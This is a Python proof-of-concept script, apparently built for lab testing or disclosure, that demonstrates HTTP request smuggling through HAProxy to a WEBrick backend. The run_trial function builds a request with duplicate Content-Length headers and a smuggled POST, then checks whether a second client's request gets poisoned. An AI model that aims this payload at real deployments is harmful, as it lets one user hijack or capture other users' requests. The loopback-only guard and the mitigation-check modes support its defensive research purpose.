#!/usr/bin/env python3
"""Loopback-only raw-socket PoC for HAProxy -> WEBrick duplicate Content-Length.

The script talks to one loopback HAProxy port and uses two independent TCP
connections per trial:
  1. attacker connection: sends an HTTP/1.1 request with two Content-Length
     headers, the first empty and the second equal to the length of a smuggled
     POST header block;
  2. victim connection: shortly afterwards sends a normal GET with
     `Connection: close` and observes which response HAProxy returns.

All bytes sent and received are preserved in the JSON evidence as base64, with
SHA-256 hashes and readable decoded fields. The Markdown output is a summary.
This script only uses the Python standard library.
"""

from __future__ import annotations

import argparse
import base64
import datetime as dt
import hashlib
import json
import re
import socket
import sys
import time
from pathlib import Path
from typing import Any


STATUS_RE = re.compile(rb"^HTTP/\d\.\d (\d{3})")


def utc_now() -> str:
    return dt.datetime.now(dt.timezone.utc).isoformat()


def b64e(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def b64d(text: str) -> bytes:
    return base64.b64decode(text)


def sha256_hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def decode_b64_text(value: Any) -> str | None:
    if not isinstance(value, str):
        return None
    try:
        return base64.b64decode(value).decode("latin1")
    except Exception:
        return None


def parse_headers(head: bytes) -> dict[str, list[str]]:
    headers: dict[str, list[str]] = {}
    for line in head.split(b"\r\n")[1:]:
        if b":" not in line:
            continue
        name, value = line.split(b":", 1)
        headers.setdefault(name.strip().lower().decode("latin1"), []).append(
            value.strip().decode("latin1")
        )
    return headers


def recv_until_response(sock: socket.socket, timeout: float) -> tuple[bytes, bool]:
    """Read one HTTP/1.1 response (Content-Length framing) from sock.

    Returns (raw_response_bytes, closed). If no complete header block arrives
    before timeout, returns whatever was received with closed=False.
    """
    deadline = time.monotonic() + timeout
    buf = b""
    while b"\r\n\r\n" not in buf:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            return buf, False
        sock.settimeout(remaining)
        try:
            data = sock.recv(65536)
        except socket.timeout:
            return buf, False
        if not data:
            return buf, True
        buf += data

    head, rest = buf.split(b"\r\n\r\n", 1)
    headers = parse_headers(head)
    content_length = None
    if "content-length" in headers:
        try:
            content_length = int(headers["content-length"][0])
        except ValueError:
            content_length = None

    if content_length is not None:
        while len(rest) < content_length:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            sock.settimeout(remaining)
            try:
                data = sock.recv(65536)
            except socket.timeout:
                break
            if not data:
                return head + b"\r\n\r\n" + rest, True
            rest += data
        return head + b"\r\n\r\n" + rest[:content_length], False

    # Fallback for responses without Content-Length: read until close/timeout.
    chunks = [buf]
    while True:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            return b"".join(chunks), False
        sock.settimeout(remaining)
        try:
            data = sock.recv(65536)
        except socket.timeout:
            return b"".join(chunks), False
        if not data:
            return b"".join(chunks), True
        chunks.append(data)


def split_response(raw: bytes) -> dict[str, Any]:
    result: dict[str, Any] = {
        "status": None,
        "status_line": None,
        "headers": {},
        "body": b"",
    }
    if b"\r\n\r\n" not in raw:
        return result
    head, body = raw.split(b"\r\n\r\n", 1)
    lines = head.split(b"\r\n")
    if lines:
        match = STATUS_RE.match(lines[0])
        if match:
            result["status"] = int(match.group(1))
        result["status_line"] = lines[0].decode("latin1")
    result["headers"] = parse_headers(head)
    result["body"] = body
    return result


def parse_echo_body(body: bytes) -> dict[str, Any] | None:
    try:
        payload = json.loads(body.decode("utf-8"))
    except Exception:
        return None
    if not isinstance(payload, dict):
        return None
    headers = []
    raw_headers = payload.get("headers", [])
    if isinstance(raw_headers, list):
        for pair in raw_headers:
            if isinstance(pair, list) and len(pair) == 2:
                headers.append(
                    [
                        decode_b64_text(pair[0]),
                        decode_b64_text(pair[1]),
                    ]
                )
    return {
        "method": decode_b64_text(payload.get("method")),
        "version": decode_b64_text(payload.get("version")),
        "uri": decode_b64_text(payload.get("uri")),
        "body": decode_b64_text(payload.get("body")),
        "headers": headers,
        "peer_addr": payload.get("peer_addr"),
        "peer_port": payload.get("peer_port"),
    }


def summarize_response(raw: bytes) -> dict[str, Any]:
    parsed = split_response(raw)
    body = parsed["body"]
    echo = parse_echo_body(body)
    return {
        "status": parsed["status"],
        "status_line": parsed["status_line"],
        "headers": parsed["headers"],
        "body_text": body.decode("latin1"),
        "echo": echo,
    }


def execute_exchange(
    host: str,
    port: int,
    payload: bytes,
    timeout: float,
) -> dict[str, Any]:
    started = time.monotonic()
    sock = socket.create_connection((host, port), timeout=timeout)
    local_port = sock.getsockname()[1]
    try:
        sock.sendall(payload)
        raw, closed = recv_until_response(sock, timeout)
    finally:
        sock.close()
    elapsed_ms = round((time.monotonic() - started) * 1000.0, 3)
    return {
        "local_port": local_port,
        "request": payload,
        "response": raw,
        "closed": closed,
        "elapsed_ms": elapsed_ms,
    }


def baseline_check(host: str, port: int, timeout: float) -> dict[str, Any]:
    request = (
        b"GET /baseline HTTP/1.1\r\n"
        b"host: lab\r\n"
        b"connection: close\r\n\r\n"
    )
    exchange = execute_exchange(host, port, request, timeout)
    response = summarize_response(exchange["response"])
    ok = (
        response["status"] == 200
        and response["echo"] is not None
        and response["echo"]["method"] == "GET"
        and response["echo"]["uri"] == "/baseline"
    )
    return {
        "ok": ok,
        "request_b64": b64e(exchange["request"]),
        "request_len": len(exchange["request"]),
        "request_sha256": sha256_hex(exchange["request"]),
        "response_b64": b64e(exchange["response"]),
        "response_len": len(exchange["response"]),
        "response_sha256": sha256_hex(exchange["response"]),
        "response": response,
    }


def run_trial(
    host: str,
    port: int,
    trial_id: str,
    delay_ms: float,
    timeout: float,
) -> dict[str, Any]:
    tag = trial_id
    victim_req = (
        f"GET /victim-{tag} HTTP/1.1\r\n"
        "host: lab\r\n"
        "connection: close\r\n\r\n"
    ).encode("ascii")
    # With the lab HAProxy config, the hop-by-hop Connection header is stripped
    # before the request bytes are forwarded to the backend. The remaining
    # request is what the reused backend connection receives as POST body.
    forwarded_victim_req = (
        f"GET /victim-{tag} HTTP/1.1\r\n"
        "host: lab\r\n\r\n"
    ).encode("ascii")

    smuggled_headers = (
        f"POST /evil-{tag} HTTP/1.1\r\n"
        "host: lab\r\n"
        f"content-length: {len(forwarded_victim_req)}\r\n\r\n"
    ).encode("ascii")
    outer_headers = (
        f"GET /outer-{tag} HTTP/1.1\r\n"
        "host: lab\r\n"
        "content-length: \r\n"
        f"content-length: {len(smuggled_headers)}\r\n\r\n"
    ).encode("ascii")
    attacker_payload = outer_headers + smuggled_headers

    attacker = execute_exchange(host, port, attacker_payload, timeout)
    attacker_resp = summarize_response(attacker["response"])

    time.sleep(max(0.0, delay_ms) / 1000.0)

    victim = execute_exchange(host, port, victim_req, timeout)
    victim_resp = summarize_response(victim["response"])

    attacker_echo = attacker_resp["echo"]
    victim_echo = victim_resp["echo"]

    outer_ok = bool(
        attacker_resp["status"] == 200
        and attacker_echo is not None
        and attacker_echo.get("method") == "GET"
        and attacker_echo.get("uri") == f"/outer-{tag}"
    )
    victim_clean = bool(
        victim_resp["status"] == 200
        and victim_echo is not None
        and victim_echo.get("method") == "GET"
        and victim_echo.get("uri") == f"/victim-{tag}"
        and victim_echo.get("body") == ""
    )
    victim_poisoned = bool(
        victim_resp["status"] == 200
        and victim_echo is not None
        and victim_echo.get("method") == "POST"
        and victim_echo.get("uri") == f"/evil-{tag}"
        and victim_echo.get("body") == forwarded_victim_req.decode("latin1")
    )
    separate_clients = attacker["local_port"] != victim["local_port"]
    same_backend_peer = bool(
        attacker_echo is not None
        and victim_echo is not None
        and attacker_echo.get("peer_addr") == victim_echo.get("peer_addr")
        and attacker_echo.get("peer_port") == victim_echo.get("peer_port")
    )
    cross_user_effect = bool(
        separate_clients
        and outer_ok
        and victim_poisoned
        and same_backend_peer
    )

    return {
        "trial": trial_id,
        "attacker": {
            "local_port": attacker["local_port"],
            "request_b64": b64e(attacker["request"]),
            "request_len": len(attacker["request"]),
            "request_sha256": sha256_hex(attacker["request"]),
            "request_escaped": attacker["request"].decode("latin1"),
            "response_b64": b64e(attacker["response"]),
            "response_len": len(attacker["response"]),
            "response_sha256": sha256_hex(attacker["response"]),
            "response": attacker_resp,
            "closed": attacker["closed"],
            "elapsed_ms": attacker["elapsed_ms"],
        },
        "victim": {
            "local_port": victim["local_port"],
            "request_b64": b64e(victim["request"]),
            "request_len": len(victim["request"]),
            "request_sha256": sha256_hex(victim["request"]),
            "request_escaped": victim["request"].decode("latin1"),
            "response_b64": b64e(victim["response"]),
            "response_len": len(victim["response"]),
            "response_sha256": sha256_hex(victim["response"]),
            "response": victim_resp,
            "closed": victim["closed"],
            "elapsed_ms": victim["elapsed_ms"],
        },
        "expected_inputs": {
            "forwarded_victim_request_escaped": forwarded_victim_req.decode("latin1"),
            "forwarded_victim_request_len": len(forwarded_victim_req),
            "smuggled_headers_len": len(smuggled_headers),
        },
        "checks": {
            "separate_frontend_connections": separate_clients,
            "attacker_outer_ok": outer_ok,
            "victim_clean": victim_clean,
            "victim_poisoned": victim_poisoned,
            "backend_peer_port_same": same_backend_peer,
            "cross_user_effect": cross_user_effect,
        },
    }


def trial_meets_mode(mode: str, trial: dict[str, Any]) -> bool:
    checks = trial["checks"]
    if mode == "positive":
        return bool(
            checks["cross_user_effect"]
            and checks["backend_peer_port_same"]
            and checks["separate_frontend_connections"]
        )
    if mode == "reject":
        return bool(
            trial["attacker"]["response"]["status"] == 400
            and checks["victim_clean"]
            and not checks["cross_user_effect"]
            and not checks["backend_peer_port_same"]
        )
    if mode == "no-reuse":
        return bool(
            trial["attacker"]["response"]["status"] == 200
            and checks["attacker_outer_ok"]
            and checks["victim_clean"]
            and not checks["cross_user_effect"]
            and not checks["backend_peer_port_same"]
        )
    raise ValueError(f"unknown mode: {mode}")


def render_markdown(result: dict[str, Any]) -> str:
    lines: list[str] = []
    lines.append(f"# PoC evidence: {result['label']}")
    lines.append("")
    lines.append(f"- Generated: `{result['generated_at_utc']}`")
    lines.append(f"- Target: `{result['target']['host']}:{result['target']['port']}`")
    lines.append(f"- Mode: `{result['mode']}`")
    lines.append(f"- Trials: `{result['summary']['trials']}`")
    lines.append(
        f"- Trials meeting expectation: `{result['summary']['expectation_met']}`"
    )
    lines.append(
        f"- Cross-user effect observed: "
        f"`{result['summary']['cross_user_observed']}`"
    )
    lines.append(f"- Delay between attacker and victim: `{result['delay_ms']} ms`")
    lines.append("")
    lines.append("## Baseline clean GET")
    lines.append("")
    b = result["baseline"]
    lines.append(f"- Status: `{b['response']['status']}`")
    lines.append(f"- OK: `{b['ok']}`")
    lines.append(f"- Request len/sha256: `{b['request_len']}` / `{b['request_sha256']}`")
    lines.append(
        f"- Response len/sha256: `{b['response_len']}` / `{b['response_sha256']}`"
    )
    lines.append("")
    lines.append("```text")
    lines.append(json.dumps(b["request_b64"]))
    lines.append("```")
    lines.append("")
    lines.append("## Trials")
    for trial in result["trials"]:
        a = trial["attacker"]
        v = trial["victim"]
        checks = trial["checks"]
        lines.append("")
        lines.append(f"### `{trial['trial']}`")
        lines.append("")
        lines.append(
            f"- Frontend client ports: attacker `{a['local_port']}`, "
            f"victim `{v['local_port']}`"
        )
        lines.append(f"- Attacker response status: `{a['response']['status']}`")
        lines.append(f"- Victim response status: `{v['response']['status']}`")
        lines.append(f"- Checks: `{json.dumps(checks, sort_keys=True)}`")
        lines.append(
            f"- Expectation met: `{trial['expectation_met']}`"
        )
        lines.append("")
        lines.append("Attacker request (exact bytes in JSON as base64):")
        lines.append("")
        lines.append("```text")
        lines.append(json.dumps(a["request_escaped"]))
        lines.append("```")
        lines.append("")
        lines.append("Victim request (exact bytes in JSON as base64):")
        lines.append("")
        lines.append("```text")
        lines.append(json.dumps(v["request_escaped"]))
        lines.append("```")
        lines.append("")
        lines.append("Victim response summary:")
        lines.append("")
        lines.append("```json")
        lines.append(json.dumps(v["response"], indent=2, sort_keys=True))
        lines.append("```")
    lines.append("")
    return "\n".join(lines)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, required=True)
    parser.add_argument(
        "--mode",
        choices=("positive", "reject", "no-reuse"),
        required=True,
    )
    parser.add_argument("--label", default="lab")
    parser.add_argument("--trials", type=int, default=5)
    parser.add_argument("--delay-ms", type=float, default=20.0)
    parser.add_argument("--timeout", type=float, default=2.0)
    parser.add_argument("--output", help="JSON evidence output path")
    parser.add_argument("--markdown", help="Markdown summary output path")
    args = parser.parse_args()

    if args.host not in ("127.0.0.1", "localhost", "::1"):
        print("refusing non-loopback target: this lab is loopback-only", file=sys.stderr)
        return 2

    baseline = baseline_check(args.host, args.port, args.timeout)
    trials = []
    for index in range(args.trials):
        trial = run_trial(
            args.host,
            args.port,
            trial_id=f"t{index}",
            delay_ms=args.delay_ms,
            timeout=args.timeout,
        )
        trial["expectation_met"] = trial_meets_mode(args.mode, trial)
        trials.append(trial)

    all_ok = baseline["ok"] and all(t["expectation_met"] for t in trials)
    result = {
        "schema": 1,
        "generated_at_utc": utc_now(),
        "label": args.label,
        "mode": args.mode,
        "target": {"host": args.host, "port": args.port},
        "delay_ms": args.delay_ms,
        "timeout_s": args.timeout,
        "baseline": baseline,
        "trials": trials,
        "summary": {
            "trials": len(trials),
            "expectation_met": sum(1 for t in trials if t["expectation_met"]),
            "cross_user_observed": sum(
                1 for t in trials if t["checks"]["cross_user_effect"]
            ),
            "backend_peer_port_same": sum(
                1 for t in trials if t["checks"]["backend_peer_port_same"]
            ),
            "all_expected": all_ok,
        },
    }

    if args.output:
        output_path = Path(args.output)
        output_path.parent.mkdir(parents=True, exist_ok=True)
        output_path.write_text(
            json.dumps(result, indent=2, sort_keys=True) + "\n",
            encoding="utf-8",
        )

    if args.markdown:
        markdown_path = Path(args.markdown)
        markdown_path.parent.mkdir(parents=True, exist_ok=True)
        markdown_path.write_text(render_markdown(result), encoding="utf-8")

    print(
        f"{args.label}: mode={args.mode} trials={len(trials)} "
        f"cross_user={result['summary']['cross_user_observed']} "
        f"backend_reuse={result['summary']['backend_peer_port_same']} "
        f"all_expected={all_ok}"
    )

    return 0 if all_ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
